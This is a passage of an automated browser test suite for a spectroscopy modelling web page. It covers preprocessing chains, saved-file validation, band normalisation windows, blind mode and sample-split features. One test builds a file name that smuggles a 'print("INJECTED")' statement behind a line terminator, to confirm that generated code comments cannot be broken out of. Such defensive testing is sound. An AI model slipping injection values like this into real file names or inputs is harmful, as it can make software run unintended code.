    await ls.setInputFiles("#analysis-open", { name, mimeType: "application/json", buffer: Buffer.from(JSON.stringify(json)) });
    await ls.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), name);
    await idle(ls);
    return ls.textContent("#file-status");
  };
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("asls(1e5,0.01)>snv")}`);
  const cardFile = await saveFile();
  check("prep later: a file with a later step is version 4; one with only the first card's steps stays version 3", [laterFile.version, laterFile.settings.preprocess, cardFile.version], [4, "median(5)>linear>band(1100,1300)>whittaker(gcv,cal)>autoscale", 3]);
  await ready(`${origin}/?lv=7`);
  await ls.setInputFiles("#analysis-open", { name: "later.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(laterFile)) });
  await ls.waitForFunction(() => /later\.json/.test(document.getElementById("file-status").textContent));
  await idle(ls);
  check(
    "prep later: opening it restores the chain on the card, and every prediction matches",
    [/all 60 saved predictions match/.test(await ls.textContent("#file-status")), await token(), await ls.inputValue("#pre-spikes"), await ls.inputValue("#pre-band-start"), await ls.inputValue("#pre-band-end"), await ls.inputValue("#pre-whittaker-scope")],
    [true, "median(5)>linear>band(1100,1300)>whittaker(gcv,cal)>autoscale", "median", "1100", "1300", "calibration"],
  );

  // Version 4 names the features it needs; a page refuses a file that needs one it does not know, one
  // without the list, and one whose model or preprocessing it cannot read (an earlier build, such as an
  // offline copy, must not fit another model in their place).
  {
    const before = await token();
    const { requires: _requires, ...withoutRequires } = laterFile;
    const statuses = [
      // ("classes", PLS-DA, is a feature this page knows: an unknown one is named here instead.)
      await openLater({ ...laterFile, requires: ["later-preprocessing", "spectral-unicorns"] }, "needs-more.json"),
      await openLater(withoutRequires, "no-requires.json"),
      await openLater({ ...laterFile, settings: { ...laterFile.settings, model: "kernel-pls" } }, "unknown-model.json"),
      await openLater({ ...laterFile, settings: { ...laterFile.settings, preprocess: "median(5)>quantum(3)" } }, "unknown-step.json"),
      // PLS-DA: settings that use it without "classes" among the features, or with classes this page cannot use, are refused.
      await openLater({ ...laterFile, settings: { ...laterFile.settings, model: "plsda", classes: "cut:10.6,11.5" } }, "plsda-unlisted.json"),
      await openLater({ ...laterFile, requires: ["later-preprocessing", "classes"], settings: { ...laterFile.settings, model: "plsda", classes: "cut:1,2,3,4,5" } }, "plsda-bad-classes.json"),
      await openLater({ ...laterFile, requires: ["later-preprocessing", "classes"], settings: { ...laterFile.settings, model: "plsda" } }, "plsda-no-classes.json"),
      // "split" is a feature this page knows: a file naming it without carrying a split is refused for that, not as unknown.
      await openLater({ ...laterFile, requires: ["later-preprocessing", "split"] }, "split-named.json"),
    ];
    check(
      "prep later: a version-4 file lists what it needs (requires), and a file needing an unknown feature, lacking the list, or with an unreadable model or chain, or using PLS-DA without \"classes\" listed or usable, is refused, nothing changed",
      [
        laterFile.requires,
        Object.hasOwn(cardFile, "requires"),
        /needs a newer version of this page: it uses spectral-unicorns\./.test(statuses[0]),
        /without the list of features it needs/.test(statuses[1]),
        /cannot read its model \("kernel-pls"\)/.test(statuses[2]),
        /cannot read its preprocess/.test(statuses[3]),
        /uses PLS-DA or classes but does not list "classes"/.test(statuses[4]),
        /cannot read its classes \("cut:1,2,3,4,5"\)/.test(statuses[5]),
        /cannot read its classes \("undefined"\)/.test(statuses[6]),
        /it requires a split but carries none/.test(statuses[7]),
        await token(),
      ],
      [["later-preprocessing"], false, true, true, true, true, true, true, true, true, before],
    );
  }

  // A band outside the window: refused with the reason, the card marks it, a wider window fits it again.
  const fitted = await ls.evaluate(() => globalThis.patworksPage.numbers().rmsecv);
  await ls.fill("#window-from", "1200");
  await ls.locator("#window-from").press("Tab");
  check(
    "prep later: a window that leaves the band outside is not fitted: the page and the card say why, the band fields are marked, the model on screen stays",
    await ls.evaluate(() => [
      document.getElementById("error").hidden,
      /^The model could not be fitted\. The normalisation band 1100–1300 nm reaches outside the window \(1200–2250 nm\)/.test(document.getElementById("error").textContent),
      /^Not fitted: The normalisation band 1100–1300 nm reaches outside the window/.test(document.getElementById("prep-summary").textContent),
      document.getElementById("pre-band-start").getAttribute("aria-invalid"),
      globalThis.patworksPage.numbers().rmsecv,
    ]),
    [false, true, true, "true", fitted],
  );
  await ls.fill("#window-from", "1000");
  await ls.locator("#window-from").press("Tab");
  // A refused band or point is never moved by a change elsewhere on the card.
  await ls.fill("#window-from", "1200");
  await ls.locator("#window-from").press("Tab");
  await ls.selectOption("#pre-scaling", "pareto");
  check(
    "prep later: with the band refused, another slot's change keeps the band as it is (still refused, the reason shown)",
    [await token(), await ls.isVisible("#error"), /^Not fitted: The normalisation band 1100–1300 nm reaches outside/.test(await ls.textContent("#prep-summary"))],
    ["median(5)>linear>band(1100,1300)>whittaker(gcv,cal)>pareto", true, true],
  );
  await ls.selectOption("#pre-scaling", "autoscale");
  await ls.fill("#window-from", "1000");
  await ls.locator("#window-from").press("Tab");
  check("prep later: a window that holds the band fits it again; the marks go", await ls.evaluate(() => [document.getElementById("error").hidden, document.getElementById("pre-band-start").hasAttribute("aria-invalid"), /^Median spike filter/.test(document.getElementById("prep-summary").textContent), globalThis.patworksPage.state().from]), [true, false, true, 1000]);
  // A saved file whose band lies outside its window: refused, saying why.
  const outsideFile = await openLater({ ...laterFile, settings: { ...laterFile.settings, from: 1200 } }, "outside.json");
  check(
    "prep later: a saved file whose band lies outside its window is not opened, and the status line says why",
    [/^outside\.json: its settings could not be fitted \(The normalisation band 1100–1300 nm reaches outside the window \(1200–2250 nm\)/.test(outsideFile), await token()],
    [true, "median(5)>linear>band(1100,1300)>whittaker(gcv,cal)>autoscale"],
  );
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("peak(1150)")}`);
  await ls.fill("#window-from", "1200");
  await ls.locator("#window-from").press("Tab");
  await ls.selectOption("#pre-filter", "sg1");
  check("prep later: a refused peak stays where it was when a derivative is chosen", [await token(), await ls.isVisible("#error"), await ls.inputValue("#pre-peak-point")], ["peak(1150)>sg(15,2,1)", true, "1150"]);
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("peak(300)")}`);
  check(
    "prep later: a link with a peak outside the spectra starts with SNV and says why",
    [await token(), /^The linked preprocessing was not fitted; the page starts with SNV and PLS\. The peak normalisation point, 300 nm, lies outside the window \(400–2250 nm\)/.test(await ls.textContent("#error"))],
    ["snv", true],
  );
  for (const bad of ["hampel(8,3)", "band(1300,1100)", "whittaker(1e9)", "snv>median(5)"]) {
    await ready(`${origin}/?lv=4&pre=${encodeURIComponent(bad)}`);
    if ((await token()) !== "snv") errors.push(`prep later: the invalid link token ${bad} was not ignored`);
  }
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("median(05)>peak(1200.50)")}`);
  check("prep later: a link with median(05)>peak(1200.50) is kept canonical", await token(), "median(5)>peak(1200.5)");

  // Another study: the band and point remembered from beer do not carry over
  // (an axis 5400-7250); an axis with five decimals (beer's + 0.00004 nm):
  // the window's edges and written positions fit, the numbers equal the API.
  const [example] = await Promise.all([ls.waitForEvent("download"), ls.locator("#script-example").tap()]);
  const exampleRows = (await readFile(await example.path(), "utf8")).trim().split("\n").map((line) => line.split(","));
  const shiftedCsv = (shift) => {
    const rows = exampleRows.map((row) => row.slice());
    const first = rows[0].findIndex((cell) => /^\d/.test(cell));
    rows[0] = rows[0].map((cell, i) => (i >= first ? String(Number(cell) + shift) : cell));
    return Buffer.from(rows.map((row) => row.join(",")).join("\n"));
  };
  await ready(`${origin}/?lv=4`);
  await ls.selectOption("#pre-scatter", "band");
  await ls.selectOption("#pre-scatter", "peak");
  await ls.selectOption("#pre-scatter", "snv");
  await ls.setInputFiles("#spectra-open", { name: "shifted.csv", mimeType: "text/csv", buffer: shiftedCsv(5000) });
  await ls.waitForFunction(() => /^Opened shifted\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(ls);
  await ls.selectOption("#pre-scatter", "band");
  const bandThere = [await token(), await ls.isHidden("#error")];
  await ls.selectOption("#pre-scatter", "peak");
  check("prep later: in another study (5400–7250) Band and Peak start from its window, not from beer's", [...bandThere, await token(), await ls.isHidden("#error")], ["band(6232,6418)", true, "peak(6326)", true]);
  await ls.setInputFiles("#spectra-open", { name: "fine.csv", mimeType: "text/csv", buffer: shiftedCsv(0.00004) });
  await ls.waitForFunction(() => /^Opened fine\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(ls);
  await ls.selectOption("#pre-scatter", "band");
  await ls.fill("#pre-band-start", "0");
  await ls.locator("#pre-band-start").press("Enter");
  await ls.fill("#pre-band-end", "3000");
  await ls.locator("#pre-band-end").press("Enter");
  const fineState = [await token(), await ls.isHidden("#error"), await ls.inputValue("#pre-band-end"), /is written 2250\.0001 \(four decimals\); the band holds the same variables\./.test(await ls.textContent("#prep-summary"))];
  const fineGap = await ls.evaluate(async (csv) => {
    const pw = await import("./patworks.js");
    await pw.load();
    const data = pw.datasets.fromCSV(csv);
    const axis = data.axis;
    const page = globalThis.patworksPage.numbers();
    const template = pw.pipeline(pw.bandNormalize({ start: axis[0], end: axis[axis.length - 1] }), pw.pls({ components: page.lv, scale: false }));
    const cv = await pw.crossValidate(template, data.role("calibration"), { method: "venetian", folds: 5 });
    return Math.max(Math.abs(cv.rmse - page.rmsecv), ...cv.predictions.values.map((v, i) => Math.abs(v - page.outOfFold[i])));
  }, shiftedCsv(0.00004).toString("utf8"));
  check(
    "prep later: an axis with five decimals: the window's edges are written 400 and 2250.0001 and fit; the numbers equal the API with the exact axis values (≤ 1e-9)",
    [...fineState, fineGap <= 1e-9],
    ["band(400,2250.0001)", true, "2250.0001", true, true],
  );

  // Switching study with a band or peak in the chain: SNV takes its place,
  // the rest of the chain stays, and the page says why (as for a link).
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("hampel(7,3)>peak(1200)>sg(15,2,1)")}`);
  await ls.setInputFiles("#spectra-open", { name: "shifted.csv", mimeType: "text/csv", buffer: shiftedCsv(5000) });
  await ls.waitForFunction(() => /^Opened shifted\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(ls);
  check(
    "prep later: opening another study while peak(1200) is in use: SNV takes its place, the rest stays, a model is fitted, and the page says why",
    [await token(), (await ls.textContent("#tile-rmsecv")) !== "–", /^The band or peak normalisation does not fit shifted\.csv; SNV takes its place\. The peak normalisation point, 1200, lies outside the window \(5400–7250\)/.test(await ls.textContent("#error"))],
    ["hampel(7,3)>snv>sg(15,2,1)", true, true],
  );
  // An edit begun before a study switch is dropped.
  await ls.selectOption("#pre-scatter", "band");
  await ls.fill("#pre-band-start", "6300");
  await ls.setInputFiles("#spectra-open", { name: "beer-again.csv", mimeType: "text/csv", buffer: shiftedCsv(0) });
  await ls.waitForFunction(() => /^Opened beer-again\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(ls);
  await ls.locator("#tile-rmsecv").tap();
  const afterSwitch = await token();
  await ls.selectOption("#pre-scatter", "band");
  check(
    "prep later: a band edit typed before a study switch is dropped; Band then starts from the new study's window",
    [afterSwitch, await token(), await ls.inputValue("#pre-band-start"), await ls.isHidden("#error")],
    ["hampel(7,3)>snv>sg(15,2,1)", "hampel(7,3)>band(1232,1418)>sg(15,2,1)", "1232", true],
  );
  // An axis finer than positions can be written (step 0.00005, five decimals): Band is refused, saying why.
  const fineRows = exampleRows.map((row) => row.slice());
  const firstColumn = fineRows[0].findIndex((cell) => /^\d/.test(cell));
  fineRows[0] = fineRows[0].map((cell, i) => (i >= firstColumn ? String(1000.12344 + (i - firstColumn) * 0.00005) : cell));
  await ls.setInputFiles("#spectra-open", { name: "ppm.csv", mimeType: "text/csv", buffer: Buffer.from(fineRows.map((row) => row.join(",")).join("\n")) });
  await ls.waitForFunction(() => /^Opened ppm\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(ls);
  await ls.selectOption("#pre-scatter", "band");
  check(
    "prep later: on an axis finer than four decimals (step 0.00005) a band is refused, and the card says why and where to go",
    [/^Not fitted: This axis is finer than band and peak positions can be written \(four decimals; its step is 0\.00005\): use the script cell/.test(await ls.textContent("#prep-summary")), await ls.isVisible("#error")],
    [true, true],
  );

  // Blind mode: the log names the later steps, and their keys are their tokens.
  await ready(`${origin}/?blind=1&lv=3&pre=${encodeURIComponent("hampel(7,3)>snv>whittaker(gcv)")}`);
  check("prep later blind: the test results stay hidden", await ls.textContent("#tile-rmsep"), "hidden");
  await ls.locator("#reveal").tap();
  await ls.selectOption("#pre-scatter", "vector");
  const entries = await ls.evaluate(() => globalThis.patworksPage.state().exposures.filter((entry) => !entry.imported).map((entry) => [entry.how, entry.model, entry.key]));
  check(
    "prep later blind: the lock and the next model are logged with their later steps in words and in the key",
    entries,
    [
      ["locked", "Hampel despiking (window 7, k 3 robust SD), SNV, smoothing (Whittaker, λ by GCV per spectrum), 400–2250 nm, 3 LV, venetian blinds (5 folds)", "hampel(7,3)>snv>whittaker(gcv)|400|2250|venetian|5||3"],
      ["seen after locking", "Hampel despiking (window 7, k 3 robust SD), vector-normalised (L2), smoothing (Whittaker, λ by GCV per spectrum), 400–2250 nm, 3 LV, venetian blinds (5 folds)", "hampel(7,3)>vector(2)>whittaker(gcv)|400|2250|venetian|5||3"],
    ],
  );
  check("prep later blind: a key logged under hampel(07,3) names the same model", await ls.evaluate(() => globalThis.patworksPage.sameModelKey("hampel(07,3)>snv|400|2250|venetian|5||3", "hampel(7,3)>snv|400|2250|venetian|5||3")), true);
  await lsContext.close();

  // iPad layout: the five slots keep one row for the default chain at every
  // iPad width, and for the first card's heaviest chains from 1080 px up; at
  // 1024 px (iPad Mini landscape) those take at most two rows, as the fonts
  // decide (one row in this container's Chromium, two in CI's); 63 px per
  // slot and no sideways scrolling everywhere.
  const rows = [];
  for (const [name, device] of [["iPad gen 7 landscape", devices["iPad (gen 7) landscape"]], ["iPad Mini landscape", devices["iPad Mini landscape"]], ["iPad gen 7 portrait", devices["iPad (gen 7)"]]]) {
    const context = await browser.newContext({ ...device });
    const p = await context.newPage();
    p.on("pageerror", (error) => errors.push(`prep layout: ${error.message}`));
    const chainsHere = name.endsWith("portrait") ? ["snv", "detrend(2)>snv"] : ["snv", "asls(1e5,0.01)>emsc(2)>sg(51,4,1)>autoscale", "asls(1e5,0.001)>rnv(25)>nw(31,31,2)>pareto", "hampel(7,3)>snv>whittaker(gcv,cal)"];
    // Portrait: a heavy chain takes at most three rows, without sideways scrolling, every control 44 px.
    if (name.endsWith("portrait")) {
      await p.goto(`${origin}/?lv=4&pre=${encodeURIComponent("hampel(7,3)>asls(1e5,0.01)>band(1100,1300)>sg(15,2,1)>autoscale")}`);
      await p.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
      await idle(p);
      const heavy = await p.evaluate(() => {
        const slots = [...document.querySelectorAll(".prep-slot")].map((s) => s.getBoundingClientRect());
        const small = [...document.querySelectorAll("#prep-card select, #prep-card input")].filter((c) => c.offsetParent !== null && c.getBoundingClientRect().height < 44);
        return [new Set(slots.map((r) => Math.round(r.top))).size <= 3, document.documentElement.scrollWidth <= innerWidth, small.length];
      });
      if (JSON.stringify(heavy) !== JSON.stringify([true, true, 0])) rows.push([name, "heavy", ...heavy, "rows<=3, no sideways, 44 px"]);
    }
    for (const chain of chainsHere) {
      await p.goto(`${origin}/?lv=4&pre=${encodeURIComponent(chain)}`);
      await p.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
      await idle(p);
      const layout = await p.evaluate(() => {
        const slots = [...document.querySelectorAll(".prep-slot")].map((s) => s.getBoundingClientRect());
        return [new Set(slots.map((r) => Math.round(r.top))).size, slots.every((r) => Math.round(r.height) === 63), document.documentElement.scrollWidth <= innerWidth];
      });
      rows.push([name, chain, ...layout]);
    }
    await context.close();
  }
  const allowedRows = (name, chain) => (chain === "snv" || chain === "detrend(2)>snv" || name !== "iPad Mini landscape" ? 1 : 2);
  check("prep later layout: five slots in one row, 63 px high, no sideways scrolling (iPad landscape: default and the first card's heaviest chains, at most two rows at 1024 px; portrait: default); a heavy chain in portrait in at most three rows", rows.filter((r) => r[1] === "heavy" || r[2] > allowedRows(r[0], r[1]) || !r[3] || !r[4]), []);
}

// Text from a file goes into comments of the generated code (file names,
// axis units): a line terminator in it must not end the comment and make the
// rest of the name code that runs with the script. A CSV whose file name
// carries a U+2028 payload is opened; the code panel's script, run in the
// script cell, must not run it.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`code comments: ${error.message}`));
  await ready(tab, `${origin}/?lv=4`);
  const [example] = await Promise.all([tab.waitForEvent("download"), tab.locator("#script-example").tap()]);
  const csvText = await readFile(await example.path(), "utf8");
  const payload = 'print("INJECTED") //';
  const name = `beer\u2028${payload}\n${payload}.csv`;
  await tab.setInputFiles("#spectra-open", { name, mimeType: "text/csv", buffer: Buffer.from(csvText) });
  await tab.waitForFunction(() => /^Opened beer/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  const code = await tab.textContent("#code");
  const live = code.split(/\r\n|[\n\r\u2028\u2029]/).filter((line) => line.trimStart().startsWith("print(\"INJECTED\")"));
  await tab.locator("#script-insert").tap();
  await tab.locator("#script-run").tap();
  await tab.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
  const output = (await tab.locator("#script-output pre").allTextContents()).join("\n");
  check(
    "code comments: a file name with line terminators stays inside its comment, and the generated script runs without running it",
    [live.length, /^Done/.test(await tab.textContent("#script-status")), output.includes("INJECTED")],
    [0, true, false],
  );
  await context.close();
}

// ---------------------------------------------------------------- calibration and test split (split-card.js)
// A role-less CSV made from beer (id, extract, spectrum: every row
// calibration) gets a test set chosen in the page with Kennard-Stone or
// DUPLEX: the card's split is pw.selectSamples's for each method and space
// (and does not depend on the reference values); applying it is a signed
// entry in the split's own record and refits with the API's numbers; once
// test results have been seen a new split needs a confirmation and is logged
// as such; blind mode; Save/Open (version 4) round-trips it, an analysis
// with another split is refused and its split offered; Run it here, the
// generated code and the script cell agree; Restore the file's roles is
// logged; a reload comes back to the split; beer's published split is
// replaced only behind an explicit choice; a page of the earlier build
// leaves the split records alone and refuses a version-4 file; iPad layout.
{
  const SEEN = "split changed after test results were seen";
  const splitContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
  const sp = await splitContext.newPage();
  sp.on("console", (message) => message.type() === "error" && errors.push(`split: ${message.text()}`));
  sp.on("pageerror", (error) => errors.push(`split: ${error.message}`));
  sp.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
  const at = async (url) => {
    await sp.goto(url);
    await sp.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(sp);
  };
  const now = () => sp.evaluate(() => globalThis.patworksPage.split());
  const pageState = () => sp.evaluate(() => globalThis.patworksPage.state());
  const stored = (key) => sp.evaluate((k) => JSON.parse(localStorage.getItem(`patworks-online:${k}:logs:v4`) ?? "null"), key);
  const own = (log) => (log ?? []).filter((entry) => !entry.imported);
  const signed = (entry) => /^[0-9a-f]{64}$/.test(entry?.mac ?? "");
  await at(`${origin}/?lv=4`);
  check(
    "split: beer's roles are named (briefly in the settings, in full in the card), the card not loaded yet",
    [await sp.textContent("#split-line"), await sp.textContent("#split-state"), (await now()).card],
    ["the file's, 40 / 20", "As in the file: 40 calibration, 20 test (the published split, Appendix A2).", null],
  );
  // Closed, the card takes no room; its button (44 px) sits in the row of file actions.
  const toggleRow = () =>
    sp.evaluate(() => {
      const toggle = document.getElementById("split-toggle").getBoundingClientRect();
      const save = document.getElementById("analysis-save").getBoundingClientRect();
      return [document.getElementById("split-card").hidden, toggle.height >= 44, toggle.top < save.bottom && save.top < toggle.bottom];
    });
  check("split: closed, the card takes no room and its button sits among the file actions (iPad landscape)", await toggleRow(), [true, true, true]);

  // The role-less file: beer's 60 rows, every one calibration.
  const roleless = await sp.evaluate(async () => {
    const pw = await import("./patworks.js");
    const beer = await pw.datasets.load("beer");
    const lines = [["id", "extract (% Plato)", ...Array.from(beer.axis, String)].join(",")];
    for (let i = 0; i < beer.rows; i++) lines.push([beer.ids[i], beer.y[i], ...Array.from(beer.X.subarray(i * beer.cols, (i + 1) * beer.cols), String)].join(","));
    return lines.join("\n") + "\n";
  });
  const openFile = async (selector, name, text, type = "text/csv") => {
    await sp.setInputFiles(selector, { name, mimeType: type, buffer: Buffer.from(text) });
    await sp.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), name, { timeout: 30000 });
    await idle(sp);
    return sp.textContent("#file-status");
  };
  check("split: the role-less CSV opens: 60 calibration rows, no test set", /60 calibration \(no test set/.test(await openFile("#spectra-open", "roleless.csv", roleless)), true);
  const baseKey = (await now()).key;
  check("split: the file assigns no test set, it says", [await sp.textContent("#split-line"), await sp.textContent("#split-state")], ["no test set (60 calibration)", "The file assigns no test set: all 60 samples are calibration."]);
  await sp.locator("#split-toggle").tap();
  await sp.waitForFunction(() => globalThis.patworksPage.split().card);
  check("split: opened, the card loads; a file without roles needs no Replace", [(await now()).card.gate, (await now()).card.previewEnabled], [false, true]);

  const choose = async ({ method, space, test = 15, components = 5, solver = "auto" }) => {
    await sp.selectOption("#split-method", method);
    await sp.selectOption("#split-space", space);
    await sp.fill("#split-test", String(test));
    await sp.locator("#split-test").dispatchEvent("change");
    if (space === "scores") {
      await sp.fill("#split-components", String(components));
      await sp.locator("#split-components").dispatchEvent("change");
      await sp.selectOption("#split-solver", solver);
    }
    await sp.locator("#split-preview").tap();
    await sp.waitForFunction(() => {
      const card = globalThis.patworksPage.split().card;
      return card.proposal || /refused/.test(card.status);
    });
    return (await now()).card;
  };
  // The same selection made with the API, from the file itself, and again with the references reversed.
  const viaApi = (text, name, o) =>
    sp.evaluate(
      async ([t, n, o]) => {
        const pw = await import("./patworks.js");
        const pick = async (file) => {
          const steps = o.space === "file" ? [] : [pw.snv()];
          const data = o.space === "file" ? file : file.window(400, 2250);
          return pw.selectSamples(data, { count: file.rows - o.test, method: o.method, ...(steps.length ? { steps } : {}), ...(o.space === "scores" ? { on: "scores", components: o.components, solver: o.solver } : {}) });
        };
        const file = n === "beer" ? await pw.datasets.load("beer") : pw.datasets.fromCSV(t, { name: n });
        const a = await pick(file);
        const b = await pick(new pw.Dataset({ ...file, y: Array.from(file.y).reverse() }));
        return { testIds: a.testIds, warnings: a.warnings, sameWithOtherReferences: JSON.stringify(a.testIds) === JSON.stringify(b.testIds) };
      },
      [text, name, o],
    );
  for (const o of [
    { method: "kennard-stone", space: "file" },
    { method: "duplex", space: "file" },
    { method: "kennard-stone", space: "model" },
    { method: "duplex", space: "model" },
    { method: "kennard-stone", space: "scores", components: 5, solver: "full" },
    { method: "duplex", space: "scores", components: 4, solver: "auto" },
  ]) {
    const card = await choose({ ...o, test: 15 });
    const api = await viaApi(roleless, "roleless.csv", { ...o, test: 15 });
    check(
      `split: ${o.method} on ${o.space}: the card's 15 test rows and warnings are pw.selectSamples's, which do not depend on the references`,
      [card.proposal?.testIds, card.proposal?.warnings, api.sameWithOtherReferences, o.method === "kennard-stone" ? /interior/.test(card.text) : !/interior/.test(card.text)],
      [api.testIds, api.warnings, true, true],
    );
  }
  check("split: the card says the selection uses the spectra only", /use the spectra only[\s\S]*the reference values play no part/.test((await now()).card.text), true);

  // Apply DUPLEX on the model's spectra, blind (the default).
  const duplex = await choose({ method: "duplex", space: "model", test: 15 });
  check("split: nothing seen yet: no confirmation asked, Apply enabled", [duplex.seenBlock, duplex.applyEnabled], [false, true]);
  await sp.locator("#split-apply").tap();
  await sp.waitForFunction((k) => globalThis.patworksPage.split().key !== k, baseKey);
  await idle(sp);
  const dx = await now();
  const dxState = await pageState();
  const dxEntries = own(dxState.curationLog);
  check(
    "split: applied: a study of its own (key, roles), blind, its record starting with one signed 'split applied' entry",
    [
      new RegExp(`^${baseKey}~split-[0-9a-f]{16}$`).test(dx.key),
      dx.split.method,
      dx.split.testIds,
      (await sp.evaluate(() => globalThis.patworksPage.numbers().ids)).slice(45),
      await sp.textContent("#tile-rmsep"),
      [dxState.blind, dxState.revealed],
      dxEntries.map((e) => [e.action, signed(e), e.testSeen]),
      dxState.exposures.filter((e) => e.how === SEEN).length,
    ],
    [true, "duplex", duplex.proposal.testIds, duplex.proposal.testIds, "hidden", [true, false], [["split applied", true, false]], 0],
  );
  check(
    "split: the card names the split chosen in the page; the six distinct splits previewed are counted, signed in its entry and marked in red",
    [
      await sp.textContent("#split-line"),
      /^Chosen in this page, not the file's roles: DUPLEX on the spectra as the model saw them \(SNV, 400–2250\), 15 test of 60 candidates.* 6 splits of this file had been previewed/.test(await sp.textContent("#split-state")),
      dxEntries[0].previewed,
      await sp.textContent("#split-line .split-late"),
    ],
    ["DUPLEX, 15 test, chosen here · 6 splits previewed", true, 6, "· 6 splits previewed"],
  );
  check(
    "split: a banner says the numbers are of a split chosen in the page, with Restore",
    await sp.evaluate(() => [document.getElementById("split-banner").hidden, document.getElementById("split-banner-text").textContent, document.getElementById("split-banner-restore").getBoundingClientRect().height >= 44]),
    [false, "This is a split of roleless.csv chosen in this page, not the file's roles: every number on this page is of this split.", true],
  );
  check("split: the file's own record holds no split entry", JSON.stringify(await stored(baseKey) ?? {}).includes("split"), false);
  // The page's numbers are the API's for the same roles.
  const apiFit = (text, name, testIds, lv, from = 400, to = 2250) =>
    sp.evaluate(
      async ([t, n, ids, k, a, b]) => {
        const pw = await import("./patworks.js");
        const file = n === "beer" ? await pw.datasets.load("beer") : pw.datasets.fromCSV(t, { name: n });
        const data = file.assignRoles({ ids: file.ids.filter((id) => !ids.includes(id)), testIds: ids }).window(a, b);
        const template = pw.pipeline(pw.snv(), pw.pls({ components: k, scale: false }));
        const cv = await pw.crossValidate(template, data.role("calibration"), { method: "venetian", folds: 5, blockSize: 1 });
        const fitted = await template.fit(data.role("calibration"));
        const predicted = await fitted.predict(data.role("test"));
        const evaluation = await pw.evaluate(data.role("test"), predicted);
        fitted.dispose();
        return { rmsecv: cv.rmse, rmsep: evaluation.rmse, oof: Array.from(cv.predictions.values), test: Array.from(predicted.values) };
      },
      [text, name, testIds, lv, from, to],
    );
  const gap = (page, api) => Math.max(Math.abs(page.rmsecv - api.rmsecv), ...page.outOfFold.map((v, i) => Math.abs(v - api.oof[i])), ...page.testPredictions.map((v, i) => Math.abs(v - api.test[i])));
  const dxNumbers = await sp.evaluate(() => globalThis.patworksPage.numbers());
  check("split: the refit equals the API's (RMSECV, every out-of-fold and test prediction, ≤ 1e-9)", gap(dxNumbers, await apiFit(roleless, "roleless.csv", dx.split.testIds, dxNumbers.lv)) <= 1e-9, true);
  // Previewing while blind shows nothing of the test set and logs nothing.
  const before = (await pageState()).exposures.length;
  const blindPreview = await choose({ method: "kennard-stone", space: "file", test: 15 });
  check("split: a preview while blind logs nothing and shows no RMSEP", [(await pageState()).exposures.length - before, /RMSEP|Plato/.test(blindPreview.text)], [0, false]);
  await sp.locator("#code-panel summary").tap();
  check(
    "split: the generated code calls selectSamples, checks the test ids, and assigns the roles",
    /const split = await pw\.selectSamples\(file\.window\(400, 2250\), \{ count: 45, method: "duplex", steps: \[pw\.snv\(\)\] \}\);\nif \(JSON\.stringify\(split\.testIds\) !== JSON\.stringify\(testIds\)\)[\s\S]*file\.assignRoles\(\{ ids: file\.ids\.filter/.test(await sp.textContent("#code")),
    true,
  );
  await sp.locator("#code-run").tap();
  await sp.waitForFunction(() => /results/.test(document.getElementById("code-status").textContent));
  check("split: Run it here: the same split from selectSamples, the same predictions", /^Same results: the same split from selectSamples \(15 test\), 45 cross-validation and 15 test predictions/.test(await sp.textContent("#code-status")), true);

  // Lock: test results seen. The script cell runs the generated code on the split.
  await sp.locator("#reveal").tap();
  await sp.locator("#script-insert").tap();
  await sp.locator("#script-run").tap();
  await sp.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 30000 });
  const printed = JSON.parse(await sp.locator("#script-output pre").first().textContent());
  const shownNumbers = await sp.evaluate(() => globalThis.patworksPage.numbers());
  check(
    "split: the generated script, run in the script cell, gives the page's RMSECV and RMSEP",
    [/^Done/.test(await sp.textContent("#script-status")), Math.abs(printed.rmsecv - shownNumbers.rmsecv) <= 1e-9, Math.abs(printed.rmsep - shownNumbers.rmsep) <= 1e-9],
    [true, true, true],
  );
  // An exclusion, then a new split after test results were seen: confirmation needed, logged.
  await sp.locator("#curation-form-panel summary").tap();
  const dropped = (await sp.evaluate(() => globalThis.patworksPage.numbers().ids))[0];
  await sp.selectOption("#exclude-id", dropped);
  await sp.locator("#exclude-id-button").tap();
  const ks = await choose({ method: "kennard-stone", space: "file", test: 15 });
  const ksApi = await sp.evaluate(
    async ([t, out]) => {
      const pw = await import("./patworks.js");
      const file = pw.datasets.fromCSV(t, { name: "roleless.csv" });
      return (await pw.selectSamples(file, { count: 44, method: "kennard-stone", included: file.ids.filter((id) => id !== out) })).testIds;
    },
    [roleless, dropped],
  );
  check(
    "split: the excluded row is no candidate (selectSamples with included); after test results were seen Apply waits for the confirmation",
    [ks.proposal.notCandidates, ks.proposal.count, ks.proposal.testIds, ks.seenBlock, ks.applyEnabled],
    [[dropped], 44, ksApi, true, false],
  );
  await sp.locator("#split-confirm").check();
  check("split: confirmed, Apply is enabled", (await now()).card.applyEnabled, true);
  // Not blind this time (and the box is ticked again for the next split).
  await sp.locator("#split-blind").uncheck();
  await sp.locator("#split-apply").tap();
  await sp.waitForFunction((k) => globalThis.patworksPage.split().key !== k, dx.key);
  await idle(sp);
  const ksNow = await now();
  const ksState = await pageState();
